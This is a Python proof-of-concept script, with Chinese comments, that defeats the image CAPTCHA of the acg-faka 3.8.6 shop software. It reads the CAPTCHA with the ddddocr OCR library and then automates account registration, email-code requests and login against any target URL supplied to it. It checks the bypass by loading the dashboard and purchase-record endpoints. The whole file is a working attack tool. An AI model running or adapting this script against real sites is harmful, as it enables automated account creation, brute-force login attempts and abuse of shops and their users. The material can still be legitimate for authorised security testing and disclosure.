#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
acg-faka (异次元发卡) 3.8.6 用户侧图形验证码 OCR 绕过 + 注册/登录自动化
适用: /user/captcha/image?action=register|login|emailRegisterCaptcha  (50x24 4位无干扰 PNG)
依赖: pip install requests ddddocr
用法: python3 acg_faka_captcha_ocr_poc.py -u https://<target>
注意: 验证码与 ACG-SHOP 会话绑定且一次性，GET 后必须用同一 session 立刻提交。
"""
import argparse
import sys
import random
import string
import requests
import ddddocr

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
ocr = ddddocr.DdddOcr(show_ad=False)


def new_session() -> requests.Session:
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "X-Requested-With": "XMLHttpRequest",
    })
    return s


def get_captcha(s: requests.Session, base: str, action: str) -> str:
    """GET 验证码 -> 同一 session 内 OCR。返回 4 位码。"""
    r = s.get(f"{base}/user/captcha/image", params={"action": action}, timeout=15)
    r.raise_for_status()
    code = ocr.classification(r.content)
    return code.strip()


def post_form(s: requests.Session, base: str, path: str, data: dict) -> dict:
    r = s.post(f"{base}{path}", data=data, timeout=20)
    try:
        return r.json()
    except Exception:
        return {"raw": r.text[:300], "status": r.status_code}


def check_captcha(s: requests.Session, base: str) -> None:
    """阴性/阳性对照：不存在用户名 -> 码对得'账号或密码错误'，码错得'验证码错误'"""
    code = get_captcha(s, base, "login")
    r = post_form(s, base, "/user/api/authentication/login", {
        "username": "ocr_probe_nouser_001",
        "password": "ProbeA1!",
        "captcha": code,
        "remember": "0",
    })
    print(f"[+] captcha={code} -> {r}")
    # 错码对照（同会话，不改动会话即可）
    code2 = get_captcha(s, base, "login")
    r2 = post_form(s, base, "/user/api/authentication/login", {
        "username": "ocr_probe_nouser_001",
        "password": "ProbeA1!",
        "captcha": "0000",
        "remember": "0",
    })
    print(f"[-] 错码对照 captcha=0000 -> {r2}")


def send_email_captcha(s: requests.Session, base: str, email: str) -> dict:
    code = get_captcha(s, base, "emailRegisterCaptcha")
    r = post_form(s, base, "/user/api/authentication/emailRegisterCaptcha", {
        "captcha": code,
        "email": email,
    })
    print(f"[+] emailRegisterCaptcha captcha={code} -> {r}")
    return r


def register(s: requests.Session, base: str, email: str, email_code: str,
             username: str, password: str) -> dict:
    code = get_captcha(s, base, "register")
    r = post_form(s, base, "/user/api/authentication/register", {
        "email": email,
        "email_captcha": email_code,
        "username": username,
        "password": password,
        "captcha": code,
        "description": "",
    })
    print(f"[+] register captcha={code} -> {r}")
    return r


def login(s: requests.Session, base: str, username: str, password: str) -> dict:
    code = get_captcha(s, base, "login")
    r = post_form(s, base, "/user/api/authentication/login", {
        "username": username,
        "password": password,
        "captcha": code,
        "remember": "0",
    })
    print(f"[+] login captcha={code} -> {r}")
    return r


def verify_session(s: requests.Session, base: str) -> None:
    r = s.get(f"{base}/user/dashboard/index", timeout=20)
    print(f"[+] dashboard {r.status_code} {len(r.content)}B")
    r2 = s.post(f"{base}/user/api/purchaseRecord/data", data={}, timeout=20)
    print(f"[+] purchaseRecord -> {r2.json() if 'json' in r2.headers.get('content-type','') else r2.text[:200]}")
    r3 = requests.post(f"{base}/user/api/purchaseRecord/data", data={}, timeout=20)
    print(f"[-] 无 Cookie 对照 -> {r3.text[:200]}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True, help="https://<target>")
    ap.add_argument("--email", help="可收信邮箱，配合 --email-code 走注册")
    ap.add_argument("--email-code", help="邮箱收到的 6 位验证码")
    ap.add_argument("--username", default="ocr" + "".join(random.choices(string.ascii_lowercase + string.digits, k=6)))
    ap.add_argument("--password", default="Aa1234567!")
    ap.add_argument("--check", action="store_true", help="只做验证码校验的阴阳对照")
    ap.add_argument("--login-only", action="store_true", help="只用已有账号登录")
    a = ap.parse_args()
    base = a.url.rstrip("/")

    if a.check:
        check_captcha(new_session(), base)
        return

    s = new_session()
    if a.login_only:
        login(s, base, a.username, a.password)
        verify_session(s, base)
        return

    if not a.email or not a.email_code:
        print("[!] 注册需 --email 与 --email-code；先单独跑 --check，再用 send_email_captcha 拿码")
        send_email_captcha(s, base, a.email or "probe@example.com")
        return

    register(s, base, a.email, a.email_code, a.username, a.password)
    if "USER_SESSION" in s.cookies:
        verify_session(s, base)
    # 二次登录复验（会话真实有效 + 可重复绕过）
    s2 = new_session()
    login(s2, base, a.username, a.password)


if __name__ == "__main__":
    main()